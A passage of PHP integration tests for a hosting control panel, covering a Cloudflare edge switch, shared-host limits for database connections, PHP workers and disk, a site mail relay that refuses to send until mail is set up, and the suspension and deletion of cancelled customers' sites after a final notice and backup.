        $switch->request($site, 'cloudflare', null);
        $drain();
        $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
        assert_same(['cloudflare', null], [$site['edge'], $site['edge_target']]);
        assert_same(['A 192.0.2.10 proxied', 'AAAA 2001:db8::10 proxied'], $records((int) $site['zone_id']));
        $vhost = (string) file_get_contents(\ManageHost\Provisioning\Paths::nginxSite((string) $site['domain']));
        assert_true(str_contains($vhost, 'ssl_verify_client on'), 'Cloudflare\'s client certificate is required again');
        assert_true(\ManageHost\Edge\EdgeTrust::needsOpen($db) === false);
    } finally {
        \ManageHost\Core\Config::set($saved);
        $db->query("UPDATE edge_nodes SET status = 'retired'");
    }
});

/** Alice's site on the control server (a shared host) for the fair-share tests, made once. */
function fairShareSite(): array
{
    $site = Itest::$db->first("SELECT * FROM sites WHERE domain = 'fair-share.test'");
    if ($site === null) {
        $id = Itest::sites()->create(Itest::$alice, 'fair-share.test', Itest::$php, false, (int) Itest::$alice['id']);
        $job = Itest::work();
        assert_same('done', $job['status'], "job log:\n" . $job['log']);
        $site = Itest::$db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    }
    return $site;
}

test('integration: on a shared host a site\'s database user is held to its connections, its disk is measured, and the customer\'s own limits win', function () {
    $db = Itest::$db;
    $site = fairShareSite();
    assert_true(\ManageHost\Provisioning\SiteLimits::onSharedHost($db, (int) $site['id']), 'alice\'s site is on the control server, a shared host');
    $limits = \ManageHost\Provisioning\SiteLimits::for($db, $site);
    assert_same([true, 4, 20, 10], [$limits['shared'], $limits['workers'], $limits['db_connections'], $limits['disk_gb']]);

    [$dbId, $name, $user] = (new DatabaseService($db, Itest::$queue))->create(Itest::$alice, 'limits', (int) $site['id'], (int) Itest::$alice['id']);
    assert_same('done', Itest::work()['status']);
    $max = fn () => array_unique(array_map('intval', Itest::$root->query("SELECT max_user_connections FROM mysql.user WHERE user = " . Itest::$root->quote($user))->fetchAll(PDO::FETCH_COLUMN)));
    assert_same([20], $max(), 'the shared-hosting default');

    try {
        $db->update('users', ['site_db_connections' => 5, 'site_php_workers' => 2], 'id = ?', [Itest::$alice['id']]);
        $prov = new \ManageHost\Provisioning\DatabaseProvisioner($db, Itest::$root, new \ManageHost\Provisioning\System());
        assert_true($prov->applyLimits((int) $db->scalar('SELECT server_id FROM `databases` WHERE id = ?', [$dbId])) >= 1);
        assert_same([5], $max(), 'the customer\'s own figure');
        assert_same(2, \ManageHost\Provisioning\SiteLimits::for($db, $site)['workers']);

        // Its PHP pool picks up the workers and the fixed memory on the next refresh.
        (new \ManageHost\Services\Placements($db))->fanOut(Itest::$queue, (int) $site['id'], 'site.vhost', [], (int) Itest::$admin['id']);
        Itest::work();
        $pool = (string) file_get_contents(\ManageHost\Provisioning\Paths::fpmPool((string) $site['php_version'], (string) $site['system_user']));
        assert_true(str_contains($pool, "pm.max_children = 2\n") && str_contains($pool, 'php_admin_value[memory_limit] = 256M'), $pool);

        // Disk: measured on its server; past 90% of its limit, an alert.
        $usage = new \ManageHost\Provisioning\SiteUsage($db, new \ManageHost\Provisioning\System());
        assert_true($usage->collect(1) >= 1);
        $row = $db->first('SELECT disk_bytes, disk_files, usage_checked_at FROM sites WHERE id = ?', [$site['id']]);
        assert_true((int) $row['disk_bytes'] > 0 && (int) $row['disk_files'] > 0 && $row['usage_checked_at'] !== null, json_encode($row));
        $db->update('users', ['site_disk_gb' => 1], 'id = ?', [Itest::$alice['id']]);
        $db->update('sites', ['disk_bytes' => 1073741824], 'id = ?', [$site['id']]);
        $alerts = array_column((new \ManageHost\Alerts\Alerts($db))->conditions(time()), null, 'key');
        assert_same('critical', $alerts["site.disk:{$site['id']}"]['severity'] ?? null, implode(', ', array_keys($alerts)));
    } finally {
        $db->update('users', ['site_db_connections' => null, 'site_php_workers' => null, 'site_disk_gb' => null], 'id = ?', [Itest::$alice['id']]);
        (new \ManageHost\Services\Placements($db))->fanOut(Itest::$queue, (int) $site['id'], 'site.vhost', [], (int) Itest::$admin['id']);
        Itest::work();
    }
});

test('integration: mail() from a site runs the relay as the site, which refuses and logs while GhostParse isn\'t set up', function () {
    $site = fairShareSite();
    $user = (string) $site['system_user'];
    $home = \ManageHost\Provisioning\Paths::siteHome($user);
    assert_true(is_file("{$home}/logs/mail.log"), 'pre-created for the site');
    $relay = dirname(__DIR__) . '/bin/mh-sendmail';
    $cmd = 'printf "To: a@example.org\nSubject: hi\n\nx" | runuser -u ' . escapeshellarg($user) . ' -- php ' . escapeshellarg($relay)
        . ' --sites-root=' . escapeshellarg(\ManageHost\Provisioning\Paths::sitesRoot()) . ' -t -i 2>&1';
    exec($cmd, $out, $code);
    assert_same(78, $code, implode("\n", $out));
    assert_true(str_contains((string) file_get_contents("{$home}/logs/mail.log"), 'not sent: Mail isn\'t set up for this site'));
    exec('printf "To: a@example.org\n\nx" | php ' . escapeshellarg($relay) . ' 2>&1', $out2, $code2);
    assert_same(78, $code2, 'root (or any account that isn\'t a site) can\'t send through it');
});

test('integration: after cancelling, sites are suspended at the end of the term and deleted 30 days on, only after a final notice and a final backup', function () {
    $db = Itest::$db;
    $now = time();
    $end = $now - 3600;
    $uid = $db->insert('users', ['name' => 'Leaving Ltd', 'email' => 'leaving@example.test', 'password_hash' => 'x', 'role' => 'customer', 'created_at' => gmdate('Y-m-d H:i:s'),
        'stripe_customer_id' => 'cus_leaving', 'stripe_subscription_id' => 'sub_leaving', 'billing_status' => 'canceled', 'billing_period_end' => gmdate('Y-m-d H:i:s', $end)]);
    $sid = $db->insert('sites', ['user_id' => $uid, 'domain' => 'leaving.test', 'system_user' => 'mh_leaving', 'php_version' => Itest::$php, 'status' => 'active', 'created_at' => gmdate('Y-m-d H:i:s')]);
    $dbid = $db->insert('databases', ['user_id' => $uid, 'site_id' => $sid, 'server_id' => 1, 'name' => 'leaving_db', 'db_user' => 'leaving_u', 'status' => 'active', 'created_at' => gmdate('Y-m-d H:i:s')]);
    $user = fn () => $db->first('SELECT * FROM users WHERE id = ?', [$uid]);
    $jobs = fn (string $type) => (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE type = ? AND site_id = ? AND status = 'queued'", [$type, $sid]);
    $mailWorks = true;
    $mailed = [];
    $closure = new \ManageHost\Billing\Closure($db, Itest::$queue, function (array $u, string $subject) use (&$mailWorks, &$mailed): bool {
        $mailed[] = $subject;
        return $mailWorks;
    });
    try {
        // On hold: nothing happens.
        $db->update('users', ['billing_hold' => 1], 'id = ?', [$uid]);
        assert_same([], array_values(array_filter($closure->run($now), fn ($l) => str_contains($l, "#{$uid}:"))));
        $db->update('users', ['billing_hold' => 0], 'id = ?', [$uid]);

        $mine = fn (int $at) => array_values(array_filter($closure->run($at), fn ($l) => str_contains($l, "#{$uid}:")));
        assert_same(["customer #{$uid}: 1 site(s) suspended (cancelled)"], $mine($now));
        assert_same(1, (int) $db->scalar('SELECT billing_suspended FROM sites WHERE id = ?', [$sid]));
        assert_same([], $mine($end + 22 * 86400));
        // Mail down: no final notice, so no deletion either.
        $mailWorks = false;
        assert_true(str_contains($mine($end + 23 * 86400)[0], 'couldn\'t be emailed'));
        assert_true(str_contains($mine($end + 31 * 86400)[0], 'couldn\'t be emailed'), 'still waiting, nothing deleted');
        assert_same(0, $jobs('site.backup') + $jobs('site.delete'));
        $mailWorks = true;
        assert_same(["customer #{$uid}: final notice sent, deletion on " . gmdate('Y-m-d', $end + 30 * 86400)], $mine($end + 23 * 86400));
        assert_true(in_array('Final notice: your sites will be deleted on ' . gmdate('j F Y', $end + 30 * 86400), $mailed, true));

        // Day 30: a backup taken after the final notice first.
        $db->query('DELETE FROM jobs WHERE site_id = ?', [$sid]);
        assert_same(["customer #{$uid}: waiting for the final backup of 1 site(s)"], $mine($end + 30 * 86400 + 60));
        assert_same(1, $jobs('site.backup'));
        assert_same(["customer #{$uid}: waiting for the final backup of 1 site(s)"], $mine($end + 30 * 86400 + 120));
        assert_same(1, $jobs('site.backup'), 'not queued twice');
        $old = $db->insert('backups', ['site_id' => $sid, 'scope' => 'full', 'kind' => 'site', 'label' => 'leaving.test', 'status' => 'done', 'trigger_type' => 'schedule', 'started_at' => gmdate('Y-m-d H:i:s', $end + 20 * 86400)]);
        assert_true(str_contains($mine($end + 30 * 86400 + 180)[0], 'waiting'), 'a backup from before the notice doesn\'t count');
        $final = $db->insert('backups', ['site_id' => $sid, 'scope' => 'full', 'kind' => 'site', 'label' => 'leaving.test', 'status' => 'done', 'trigger_type' => 'manual', 'started_at' => gmdate('Y-m-d H:i:s', $end + 30 * 86400 + 200)]);
        assert_same(["customer #{$uid}: closed: 1 site(s) and 1 database(s) deleted after their final backups"], $mine($end + 30 * 86400 + 300));
        assert_same(1, $jobs('site.delete'));
        assert_same('deleting', $db->scalar('SELECT status FROM `databases` WHERE id = ?', [$dbid]));
        assert_same((string) $final, $user()['billing_final_backups']);
        assert_true($user()['billing_closed_at'] !== null);
        assert_same([], $mine($end + 40 * 86400), 'closed: nothing more until the final backup expires');
        $db->query('DELETE FROM backups WHERE id = ?', [$old]);
    } finally {
        $db->query('DELETE FROM jobs WHERE site_id = ? OR database_id = ?', [$sid, $dbid]);
        $db->query('DELETE FROM backups WHERE site_id = ?', [$sid]);
        $db->query('DELETE FROM `databases` WHERE id = ?', [$dbid]);
        $db->query('DELETE FROM sites WHERE id = ?', [$sid]);
        $db->query('DELETE FROM billing_events WHERE user_id = ?', [$uid]);
        $db->query('DELETE FROM users WHERE id = ?', [$uid]);
    }
});

test('integration: the usage page shows each customer only their own sites, with disk, databases and traffic against the share', function () {
    $db = Itest::$db;
    $site = fairShareSite();
    $db->update('sites', ['disk_bytes' => 5 * 1073741824, 'disk_files' => 1234, 'usage_checked_at' => gmdate('Y-m-d H:i:s')], 'id = ?', [$site['id']]);
    $day = gmdate('Y-m-d', time() - 86400);
    if (gmdate('d') !== '01') {
        $db->query('INSERT INTO site_daily (site_id, day, requests, bytes_out) VALUES (?, ?, 1000, 2147483648) ON DUPLICATE KEY UPDATE requests = 1000, bytes_out = 2147483648', [$site['id'], $day]);
    }
    try {
        $rows = (new \ManageHost\Reports\Usage($db))->sites((int) Itest::$alice['id']);
        $mine = array_column(Itest::$db->all('SELECT domain FROM sites WHERE user_id = ?', [Itest::$alice['id']]), 'domain');
        assert_same([], array_values(array_diff(array_column($rows, 'domain'), $mine)), 'only her own');
        $r = $rows[array_search('fair-share.test', array_column($rows, 'domain'), true)];
        assert_same([5 * 1073741824, 10 * 1073741824, 1234, true], [$r['disk_bytes'], $r['disk_limit_bytes'], $r['disk_files'], $r['shared']]);
        if (gmdate('d') !== '01') {
            assert_true($r['bytes_out'] >= 2147483648 && $r['requests'] >= 1000, json_encode($r));
        }
        $html = \ManageHost\Core\View::capture('usage/index', ['title' => 'Usage', 'admin' => false, 'sites' => $rows, 'mailPerHour' => 200]);
        assert_true(str_contains($html, '5.0 GB') && str_contains($html, 'of 10 GB') && str_contains($html, '50%'), $html);
        assert_true(!str_contains($html, '<th>Customer</th>'));
        $all = (new \ManageHost\Reports\Usage($db))->sites(null);
        assert_true(count(array_unique(array_column($all, 'customer'))) > 1, 'admins see every customer');
    } finally {
        $db->update('sites', ['disk_bytes' => null, 'disk_files' => null, 'usage_checked_at' => null], 'id = ?', [$site['id']]);
        $db->query('DELETE FROM site_daily WHERE site_id = ? AND day = ?', [$site['id'], $day]);
    }
});
